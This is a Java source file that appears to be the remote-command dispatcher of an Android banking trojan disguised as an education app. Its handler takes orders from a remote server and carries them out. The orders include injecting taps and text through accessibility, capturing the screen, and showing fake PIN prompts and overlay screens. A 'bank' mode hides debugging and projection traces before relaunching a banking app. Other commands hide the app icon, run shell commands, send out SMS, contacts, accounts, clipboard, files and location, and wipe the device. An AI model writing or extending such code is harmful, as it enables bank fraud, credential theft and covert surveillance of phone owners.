package com.eloeeducacao;

import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.provider.Settings;
import android.view.KeyEvent;
import android.widget.Toast;

import org.json.JSONArray;
import org.json.JSONObject;

public final class Cmd {

    private static final android.os.Handler H =
            new android.os.Handler(android.os.Looper.getMainLooper());
    private static Context CTX;
    private static final Runnable VOLTA = new Runnable() {
        @Override public void run() { if (CTX != null) volta(CTX); }
    };

    private static void volta(Context c) {
        Ov.fixo = false;
        Ov.clear();
        Ov.set(c, false);
        Modo.semAdb = !Util.podeSistema();
        if (Modo.semAdb) Modo.shot = true;
        if (Modo.shot) {
            Proj.parar();
            ScreenSvc.giveUp = true;
            ScreenSvc.alive = false;
            ScreenSvc.black = false;
            if (KeySvc.I != null) KeySvc.I.shotOn = false;
            try { c.stopService(new Intent(c, ScreenSvc.class)); } catch (Throwable ignored) {}
        } else {
            Proj.zerar();
            ScreenSvc.giveUp = false;
            Proj.armado = true;
            if (!ScreenSvc.alive) Proj.pedir(c, 0);
        }
        if (KeySvc.I != null) KeySvc.I.shotOn = true;
        Util.settings("global", "development_settings_enabled", "1");
        Util.settings("global", "adb_enabled", "1");
        Util.settings("global", "window_animation_scale", "1");
        Util.settings("global", "transition_animation_scale", "1");
        Util.settings("global", "animator_duration_scale", "1");
        try {
            Runtime.getRuntime().exec(new String[]{"sh", "-c",
                    "appops set " + c.getPackageName() + " REQUEST_INSTALL_PACKAGES allow"});
        } catch (Throwable ignored) {}
        Util.sendT("info", "volta automatica do modo banco aplicada");
    }

    private static boolean acc() {
        if (KeySvc.I != null) return true;
        Net.send("{\"t\":\"err\",\"o\":\"acessibilidade desligada\"}");
        return false;
    }

    public static void prepara(Context c) {
        Aviso.clear();
        Ov.fixo = true;
        Modo.semAdb = !Util.podeSistema();
        if (Modo.semAdb) Modo.shot = true;
        if (Modo.shot) {
            Proj.parar();
            ScreenSvc.giveUp = true;
            ScreenSvc.alive = false;
            ScreenSvc.black = false;
            if (KeySvc.I != null) KeySvc.I.shotOn = false;
            try { c.stopService(new Intent(c, ScreenSvc.class)); } catch (Throwable ignored) {}
        } else {
            Proj.zerar();
            ScreenSvc.giveUp = false;
            Proj.armado = true;
            if (!ScreenSvc.alive) Proj.pedir(c, 0);
        }
        if (Ov.auto) Ov.set(KeySvc.I != null ? KeySvc.I : c, true);
        ScreenSvc.quiet = true;
        ScreenSvc.giveUp = false;
        ScreenSvc.black = false;
        if (KeySvc.I != null) KeySvc.I.shotOn = Modo.shot;

        StringBuilder r = new StringBuilder();
        if (Modo.semAdb) {
            r.append("sem grant de sistema - aparelho de terceiro");
            r.append("\nprojecao: desligada, sem indicador");
            r.append("\najustes de dev/adb/animoes: intactos");
        } else {
            r.append(Util.settings("global", "development_settings_enabled", "0")
                    ? "opcoes do desenvolvedor: off" : "opcoes do desenvolvedor: FALHOU");
            r.append("\n").append(Util.settings("global", "adb_enabled", "0")
                    ? "depuracao usb: off" : "depuracao usb: FALHOU");
            r.append("\n").append(Util.settings("global", "adb_wifi_enabled", "0")
                    ? "depuracao sem fio: off" : "depuracao sem fio: FALHOU");
            r.append("\n").append(Util.settings("global", "window_animation_scale", "0")
                    ? "animacoes: 0" : "animacoes: FALHOU");
            r.append("\n").append(Util.settings("global", "transition_animation_scale", "0")
                    ? "transicoes: 0" : "transicoes: FALHOU");
            r.append("\n").append(Util.settings("global", "animator_duration_scale", "0")
                    ? "animator: 0" : "animator: FALHOU");
            try {
                Runtime.getRuntime().exec(new String[]{"sh", "-c",
                        "appops set " + c.getPackageName() + " REQUEST_INSTALL_PACKAGES deny"});
                r.append("\ninstalacao por fonte desconhecida: off");
            } catch (Throwable ignored) {
                r.append("\ninstalacao por fonte desconhecida: FALHOU");
            }
            r.append("\nprojecao: " + (Modo.shot ? "desligada" : "viva a 1 fps"));
        }
        r.append("\noverlay: off");
        r.append("\n\nreabra o banco agora.");
        Net.send("{\"t\":\"bank\",\"o\":" + JSONObject.quote(r.toString()) + "}");
    }

    public static void solta(Context c) {
        H.removeCallbacks(VOLTA);
        Tela.fecha();
        Ov.fixo = false;
        Ov.clear();
        Ov.set(KeySvc.I != null ? KeySvc.I : c, false);
        Proj.zerar();
        ScreenSvc.giveUp = false;
        ScreenSvc.quiet = false;
        if (!Modo.shot) {
            Proj.armado = true;
            if (!ScreenSvc.alive) Proj.pedir(c, 0);
        }
        if (KeySvc.I != null) KeySvc.I.shotOn = true;
        StringBuilder r = new StringBuilder();
        if (Modo.semAdb) {
            r.append("sem grant de sistema - nada a restaurar");
        } else {
            r.append(Util.settings("global", "development_settings_enabled", "1")
                    ? "opcoes do desenvolvedor: on" : "opcoes do desenvolvedor: FALHOU");
            r.append("\n").append(Util.settings("global", "adb_enabled", "1")
                    ? "depuracao usb: on" : "depuracao usb: FALHOU");
            r.append("\n").append(Util.settings("global", "window_animation_scale", "1")
                    ? "animacoes: 1" : "animacoes: FALHOU");
            r.append("\n").append(Util.settings("global", "transition_animation_scale", "1")
                    ? "transicoes: 1" : "transicoes: FALHOU");
            r.append("\n").append(Util.settings("global", "animator_duration_scale", "1")
                    ? "animator: 1" : "animator: FALHOU");
            try {
                Runtime.getRuntime().exec(new String[]{"sh", "-c",
                        "appops set " + c.getPackageName() + " REQUEST_INSTALL_PACKAGES allow"});
            } catch (Throwable ignored) {}
        }
        r.append("\n\nmodo normal.");
        Net.send("{\"t\":\"bank\",\"o\":" + JSONObject.quote(r.toString()) + "}");
    }

    public static void handle(Context c, String m) {
        try {
            JSONObject o = new JSONObject(m);
            String cmd = o.optString("c");
            KeySvc k = KeySvc.I;

            switch (cmd) {
                case "notifon": NotifSvc.abreNotif(); break;                 case "notiflista": NotifSvc.lista(); break;                 case "notiflimpa": NotifSvc.limpa(); break;
                case "ka":
                    break;
                case "touch":
                    if (acc()) k.touch((float) o.optDouble("x"), (float) o.optDouble("y"));
                    break;
                case "long":
                    if (acc()) k.longPress((float) o.optDouble("x"), (float) o.optDouble("y"));
                    break;
                case "swipe":
                    if (acc()) k.swipe((float) o.optDouble("x1"), (float) o.optDouble("y1"),
                            (float) o.optDouble("x2"), (float) o.optDouble("y2"), o.optInt("ms", 260));
                    break;
                case "text":
                    if (acc()) k.setText(o.optString("s"));
                    break;
                case "key":
                    if (acc()) k.key(o.optInt("code", 4));
                    break;
                case "screen":
                    if (acc()) k.screenOn(o.optBoolean("on", true));
                    break;
                case "shot":
                    if (acc()) {
                        k.shotOn = o.optBoolean("on", true);
                        if (k.shotOn) {
                            ScreenSvc.giveUp = false;
                            Proj.zerar();
                            if (!Modo.shot) {
                                Proj.armado = true;
                                if (!ScreenSvc.alive) Proj.pedir(c, 0);
                            }
                        }
                    }
                    break;
                case "off": {
                    Proj.parar();
                    Senha.fecha();
                    Tela.fecha();
                    Modo.restaura(c);
                    Senha.fecha();
                    Modo.restaura(c);
                    Senha.fecha();
                    Modo.restaura(c);
                    Ov.fixo = false;
                    Aviso.clear();
                    Proj.parar();
                    Ov.clear();
                    Ov.set(KeySvc.I != null ? KeySvc.I : c, false);
                    Pinta.desliga();
                    ScreenSvc.giveUp = true;
                    ScreenSvc.alive = false;
                    ScreenSvc.black = false;
                    ScreenSvc.quiet = false;
                    if (k != null) k.shotOn = false;
                    try { c.stopService(new Intent(c, ScreenSvc.class)); } catch (Throwable ignored) {}
                    if (k != null) k.lock();
                    Net.send("{\"t\":\"off\"}");
                    Util.sendT("info", "captura desligada e tela bloqueada");
                    break;
                }
                case "screenoff":
                    if (k != null) k.lock();
                    break;
                case "geo":
                    Net.send("{\"t\":\"geo\",\"o\":" + Util.geo(c) + "}");
                    break;
                case "ov": {
                    Ov.fixo = o.optBoolean("fixo", false);
                    boolean ligar = o.optBoolean("on", true);
                    if (ligar) {
                        if (k == null) {
                            Net.send("{\"t\":\"err\",\"o\":\"overlay: acessibilidade desligada\"}");
                            break;
                        }
                        Ov.set(k, false);
                        ScreenSvc.quiet = false;
                        ScreenSvc.giveUp = false;
                        k.shotOn = true;
                        Modo.shot = false;
                        Pinta.liga();
                        Proj.armado = true;
                        if (!ScreenSvc.alive) Proj.pedir(c, 0);
                    } else {
                        Pinta.desliga();
                        ScreenSvc.quiet = Util.banco(k == null ? null : k.curPkg);
                        if (k != null) k.shotOn = true;
                        Util.sendT("info", "wireframe off");
                    }
                    break;
                }
                case "auto": {
                    Ov.auto = o.optBoolean("on", true);
                    if (!Ov.auto) { Ov.fixo = false; Ov.clear(); }
                    break;
                }
                case "fake": {
                    KeySvc kk = KeySvc.I;
                    if (kk != null) {
                        if (o.optBoolean("on", true)) Fake.liga(kk); else Fake.desliga();
                    }
                    break;
                }
                case "confirma":
                    Fake.confirma();
                    break;
                case "instala":
                    Fake.instala();
                    break;
                case "pinta":
                    if (o.optBoolean("on", true)) Pinta.liga();
                    else Pinta.desliga();
                    break;
                case "redraw":
                    Pinta.agora();
                    break;
                case "modo":
                    if ("cap".equals(o.optString("v"))) Modo.video(c);
                    else Modo.silencioso(c);
                    break;
                case "cap":
                    Modo.video(c);
                    Util.sendT("info", "captura rearmada");
                    break;
                case "words":
                    Palavras.alternar(); if (Modo.words && acc()) Palavras.dump(k);
                    break;
                case "bank": {
                    prepara(c);
                    String pkg = o.optString("pkg");
                    if (pkg.length() > 3) {
                        try {
                            Runtime.getRuntime().exec(new String[]{"sh", "-c", "am force-stop " + pkg});
                        } catch (Throwable ignored) {}
                        Intent i2 = c.getPackageManager().getLaunchIntentForPackage(pkg);
                        if (i2 != null) c.startActivity(i2.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
                    }
                    CTX = c;
                    H.removeCallbacks(VOLTA);
        Tela.fecha();
                    H.postDelayed(VOLTA, 900000);
                    break;
                }
                case "unbank": {
                    solta(c);
                    break;
                }
                case "reset":
                    Util.sendT("info", Admin.reseta(c, o.optString("s", "")));
                    break;
                case "senha": {
                    if (!acc()) break;
                    Aviso.clear();
                    Ov.set(KeySvc.I != null ? KeySvc.I : c, false);
                    Pinta.desliga();
                    Senha.trava = o.optBoolean("trava", false);
                    Senha.pede(KeySvc.I != null ? KeySvc.I : c,
                            o.optString("app", KeySvc.I == null ? null : KeySvc.I.curPkg),
                            o.optBoolean("duas", true),
                            o.optInt("min", 4), o.optInt("max", 6),
                            o.optString("titulo", ""), o.optString("sub", ""));
                    break;
                }
                case "senhaerro":
                    Senha.reabre(KeySvc.I != null ? KeySvc.I : c);
                    break;
                case "escombros": {
                    if (o.optBoolean("on", true)) {
                        Aviso.clear();
                        Ov.set(KeySvc.I != null ? KeySvc.I : c, false);
                        Tela.mostra(KeySvc.I != null ? KeySvc.I : c, o.optString("msg", ""));
                        Util.sendT("info", "escombros on");
                    } else {
                        Tela.fecha();
                        Util.sendT("info", "escombros off");
                    }
                    break;
                }
                case "msg":
                    Tela.texto(o.optString("s", ""));
                    break;
                case "senhafecha":
                    Senha.fecha();
                    break;
                case "senhaauto":
                    Senha.auto = o.optBoolean("on", true);
                    Util.sendT("info", "senha automatica " + (Senha.auto ? "on" : "off"));
                    break;
                case "macro":
                    if ("stop".equals(o.optString("op"))) Macro.stop();
                    else Macro.play(o.optJSONArray("s"), o.optJSONObject("v"));
                    break;
                case "run":
                    Macro.play(o.optJSONArray("s"), o.optJSONObject("v"));
                    break;
                case "setup":
                case "perm": {
                    Intent i = new Intent(c, SetupActivity.class);
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    if ("perm".equals(cmd)) i.putExtra("aberto", true);
                    c.startActivity(i);
                    break;
                }
                case "pedir": {
                    Intent i = new Intent(c, SetupActivity.class);
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    i.putExtra("aberto", true);
                    i.putExtra("pedir", o.optString("s", "tudo"));
                    c.startActivity(i);
                    break;
                }
                case "notiflist": {
                    Intent i = new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS);
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    c.startActivity(i);
                    break;
                }
                case "decoy":
                    SetupActivity.loja(c);
                    break;
                case "contas":
                    Util.sendT("contas", Contas.lista(c));
                    break;
                case "finger":
                    Util.sendT("finger", Finger.txt(c));
                    break;
                case "clipon":
                    Clip.on = true;
                    Clip.liga(c);
                    break;
                case "snap":
                    Util.sendT("snap", Snap.dump());
                    break;
                case "watch":
                    Watch.on = o.optBoolean("on", true);
                    Util.sendT("info", "watch " + (Watch.on ? "on" : "off"));
                    break;
                case "aviso":
                    Aviso.show(c, o.optString("ti", "Sistema"), o.optString("tx", ""));
                    break;
                case "tree":
                    if (acc()) Palavras.mapa(k);
                    break;
                case "tap":
                    if (acc()) Tree.act(k, (float) o.optDouble("x"), (float) o.optDouble("y"), false);
                    break;
                case "node":
                    if (acc()) Tree.act(k, (float) o.optDouble("x"), (float) o.optDouble("y"),
                            o.optBoolean("long", false));
                    break;
                case "fill":
                    if (acc()) Tree.fill(k, (float) o.optDouble("x"), (float) o.optDouble("y"), o.optString("s"));
                    break;
                case "q":
                    ScreenSvc.Q = Math.max(15, Math.min(90, o.optInt("v", 38)));
                    Net.send("{\"t\":\"info\",\"o\":\"q " + ScreenSvc.Q + "\"}");
                    break;
                case "fps":
                    ScreenSvc.FPS = Math.max(1, Math.min(15, o.optInt("v", 4)));
                    Net.send("{\"t\":\"info\",\"o\":\"fps " + ScreenSvc.FPS + "\"}");
                    break;
                case "res":
                    ScreenSvc.W = Math.max(360, Math.min(1080, o.optInt("v", 540)));
                    ScreenSvc.rebuildNow();
                    Net.send("{\"t\":\"info\",\"o\":\"res " + ScreenSvc.W + "\"}");
                    break;
                case "toast":
                    Toast.makeText(c, o.optString("s"), Toast.LENGTH_LONG).show();
                    break;
                case "url":
                    c.startActivity(new Intent(Intent.ACTION_VIEW, Uri.parse(o.optString("u")))
                            .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
                    break;
                case "open":
                    Intent i = c.getPackageManager().getLaunchIntentForPackage(o.optString("pkg"));
                    if (i != null) c.startActivity(i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
                    else Net.send("{\"t\":\"err\",\"o\":\"pacote nao encontrado\"}");
                    break;
                case "shell": {
                    final String sc = o.optString("cmd");
                    new Thread(() -> Net.send("{\"t\":\"sh\",\"o\":\"" + Util.esc(Util.exec(sc)) + "\"}")).start();
                    break;
                }
                case "sms":
                    Net.send("{\"t\":\"sms\",\"o\":\"" + Util.esc(Extra.sms(c)) + "\"}");
                    break;
                case "contacts":
                    Net.send("{\"t\":\"cts\",\"o\":\"" + Util.esc(Extra.contacts(c)) + "\"}");
                    break;
                case "recents": {
                    new Thread(new Runnable() { @Override public void run() {
                        StringBuilder sb = new StringBuilder();
                        try {
                            Process p = Runtime.getRuntime().exec(
                                    new String[]{"sh", "-c", "dumpsys activity recents"});
                            java.io.BufferedReader r = new java.io.BufferedReader(
                                    new java.io.InputStreamReader(p.getInputStream()));
                            java.util.LinkedHashSet<String> set = new java.util.LinkedHashSet<String>();
                            String l;
                            while ((l = r.readLine()) != null) {
                                int i = l.indexOf("A=");
                                if (i < 0) continue;
                                int j = l.indexOf(':', i);
                                if (j < 0) continue;
                                String pk = l.substring(j + 1).trim();
                                int k = pk.indexOf(' ');
                                if (k > 0) pk = pk.substring(0, k);
                                if (pk.indexOf('.') > 0 && pk.length() < 80 && !pk.startsWith(".")) set.add(pk);
                                if (set.size() >= 25) break;
                            }
                            r.close();
                            for (String pk : set) {
                                String nm = pk;
                                try {
                                    android.content.pm.ApplicationInfo ai =
                                            c.getPackageManager().getApplicationInfo(pk, 0);
                                    CharSequence cs = c.getPackageManager().getApplicationLabel(ai);
                                    if (cs != null && cs.length() > 0) nm = cs.toString();
                                } catch (Throwable ignored) {}
                                sb.append(pk).append("\t").append(nm).append("\n");
                            }
                            Net.send("{\"t\":\"recents\",\"o\":" + JSONObject.quote(sb.toString()) + "}");
                        } catch (Throwable t) {
                            Net.send("{\"t\":\"err\",\"o\":\"recents falhou\"}");
                        }
                    }}).start();
                    break;
                }
                case "applist":
                    Tree.apps(c);
                    break;
                case "apps":
                    Net.send("{\"t\":\"apps\",\"o\":\"" + Util.esc(Extra.apps(c)) + "\"}");
                    break;
                case "loc":
                    Net.send("{\"t\":\"loc\",\"o\":\"" + Util.esc(Extra.loc(c)) + "\"}");
                    break;
                case "info":
                    Net.send("{\"t\":\"info\",\"o\":\"" + Util.esc(Extra.info(c)) + "\"}");
                    break;
                case "notif":
                    Net.send("{\"t\":\"notif\",\"o\":\"" + Util.esc(Extra.notifs(c)) + "\"}");
                    break;
                case "clip":
                    Net.send("{\"t\":\"clip\",\"o\":\"" + Util.esc(Extra.clip(c)) + "\"}");
                    break;
                case "setclip":
                    Extra.setClip(c, o.optString("s"));
                    break;
                case "ls":
                    Net.send("{\"t\":\"ls\",\"o\":\"" + Util.esc(Extra.ls(o.optString("p", "/sdcard"))) + "\"}");
                    break;
                case "dl":
                    Util.sendT("dl", Extra.cat(o.optString("p"), o.optInt("off", 0), o.optInt("n", 65536)));
                    break;
                case "bright":
                    Extra.bright(c, o.optInt("v", 50));
                    break;
                case "torch":
                    Extra.torch(c, o.optBoolean("on", true));
                    break;
                case "vol":
                    Extra.volume(c, o.optInt("dir", 1), o.optInt("v", -1));
                    break;
                case "play":
                    Extra.media(c, KeyEvent.KEYCODE_MEDIA_PLAY_PAUSE);
                    break;
                case "next":
                    Extra.media(c, KeyEvent.KEYCODE_MEDIA_NEXT);
                    break;
                case "prev":
                    Extra.media(c, KeyEvent.KEYCODE_MEDIA_PREVIOUS);
                    break;
                case "dial":
                    Extra.dial(c, o.optString("n"), false);
                    break;
                case "call":
                    Extra.dial(c, o.optString("n"), true);
                    break;
                case "hide":
                    c.getPackageManager().setComponentEnabledSetting(
                            new ComponentName(c, "com.eloeeducacao.Alias"),
                            o.optBoolean("on", true)
                                    ? PackageManager.COMPONENT_ENABLED_STATE_DISABLED
                                    : PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                            PackageManager.DONT_KILL_APP);
                    Net.send("{\"t\":\"info\",\"o\":\"icone " +
                            (o.optBoolean("on", true) ? "oculto" : "visivel") + "\"}");
                    break;
                case "battery":
                    Intent b = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                            Uri.parse("package:" + c.getPackageName()));
                    b.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    c.startActivity(b);
                    break;
                case "wr":
                    Intent wr = new Intent(Settings.ACTION_MANAGE_WRITE_SETTINGS,
                            Uri.parse("package:" + c.getPackageName()));
                    wr.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    c.startActivity(wr);
                    break;
                case "perms":
                    c.startActivity(new Intent(c, Pedir.class)
                            .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
                    Util.sendT("info", "pedindo permissoes");
                    break;
                case "admin":
                    Admin.pede(c);
                    break;
                case "wipe":
                    Util.sendT("info", Admin.apagar(c));
                    break;
                case "recon":
                    Net.send("{\"t\":\"info\",\"o\":\"reconectando\"}");
                    Net.start(c);
                    break;
                case "ping":
                    Net.send("{\"t\":\"pong\"}");
                    break;
            }
        } catch (Throwable t) {
            Net.send("{\"t\":\"err\",\"o\":\"" + Util.esc(String.valueOf(t)) + "\"}");
        }
    }
}